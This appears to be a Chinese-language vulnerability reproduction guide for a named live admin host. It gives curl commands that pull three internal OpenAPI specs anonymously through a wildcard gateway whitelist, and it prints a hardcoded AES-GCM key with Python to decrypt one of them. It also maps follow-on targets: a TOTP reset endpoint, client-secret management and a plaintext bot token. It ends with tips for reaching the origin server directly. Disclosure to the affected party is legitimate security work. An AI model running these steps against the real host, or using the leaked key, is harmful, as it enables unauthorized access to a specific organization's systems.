# 前置条件
- 目标可达：CDN 或源站直连 18.138.108.53 + `Host: test-adadmin.devadcs01.top`
- 全程无需任何 token / Cookie / 签名
- 解 ssp-system 信封时需 python3 + cryptography（`pip install cryptography`）

# 一、匿名拉取三份 OpenAPI 文档（核心利用点）
网关白名单按 `/*/v3/api-docs` 通配放行，`system` / `ssp-system` / `auth` 三份内部文档零凭据可读：

```bash
B=https://test-adadmin.devadcs01.top
# 1) system 服务：明文，291 个端点
curl -sk --noproxy '*' "$B/api/admin-api/system/v3/api-docs" -H "User-Agent: <any>" -o system.json
# 2) ssp-system 服务：AES-256-GCM 信封加密，235 个端点
curl -sk --noproxy '*' "$B/api/admin-api/ssp-system/v3/api-docs" -H "User-Agent: <any>" -o ssp.b64
# 3) auth 服务：明文，2 个端点（登录面）
curl -sk --noproxy '*' "$B/api/admin-api/auth/v3/api-docs" -H "User-Agent: <any>" -o auth.json
```

# 二、解 ssp-system 信封（密钥复用前端 bundle）
前端 bundle 硬编码 AES-256-GCM 密钥，从 `/assets/index-BR6rGui3.js`（或当期 bundle）grep `Uint8Array.from` 提取 32B 密钥字面量：
`d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a`

```python
import base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
key = bytes.fromhex("d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a")
raw = base64.b64decode(open("ssp.b64","rb").read())
# 密文格式 = base64(nonce12 || ct_and_tag)，nonce=前12字节，无 AAD
pt = AESGCM(key).decrypt(raw[:12], raw[12:], None)
open("ssp.json","wb").write(pt)   # 322465B / 235 条 path
```

# 三、判据（什么算命中）
- 三份文档均返回 HTTP 200、`Content-Type: application/json`
- system.json 明文 OpenAPI，`paths` 含 `/user/getGoogleKey`（summary「查看google密钥」）、`/config/getConfigByKey`、`/common/uploadFile`、`/legacy/security/totp/reset`（summary「受控重置共用验证器」），共 291 条
- ssp.b64 为 AES-GCM 信封，解密后 GCM tag 校验通过（硬判据），明文含 `/ssp/openapiClientSecret/{list,create,prepare,activate,emergency}`、`/ssp/tg-notify/bot/page`（Token 明文返回）、`/ssp/user/page`、`/ssp/security-whitelist/{create,update,delete}`
- auth.json 含 `/v1/ad/user/login`、`/v1/ad/user/loginOut`
- 对照 `/api/admin-api/advertise/v3/api-docs` 与 `/api/admin-api/payment/v3/api-docs` → 404（证明是网关按 `/*/v3/api-docs` 通配放行，而非这两服务无文档）

# 四、后续利用价值（给验证者的地图）
- 文档含完整参数 schema（int64/maxLength/pattern 约束），可直接构造合法请求
- `/legacy/security/totp/reset`「受控重置共用验证器」是登录门（Google TOTP 强校验）下唯一可用于重置 TOTP 的接口
- `/ssp/openapiClientSecret/{list,create,prepare,activate,emergency}` 为 OpenAPI 客户端密钥生命周期管理
- `/ssp/tg-notify/bot/page` 仅超管、Token 明文返回

# 五、失败常见原因
- 连接失败/超时：走本地代理被劫持，加 `--noproxy '*'`，或 `--resolve test-adadmin.devadcs01.top:443:18.138.108.53` 直连源站
- ssp 信封解密报 `InvalidTag`：nonce 是 base64 解码后的前 12 字节（不是前 12 个 base64 字符）；密钥取自当前线上 bundle，若 bundle 升级需重新 grep
- advertise / payment 返回 404 是预期的对照结果，不是失败
- 若 system/auth 也变 404，说明网关白名单已收敛，本通配放行结论失效，重新探 `/*/v3/api-docs` 的存活前缀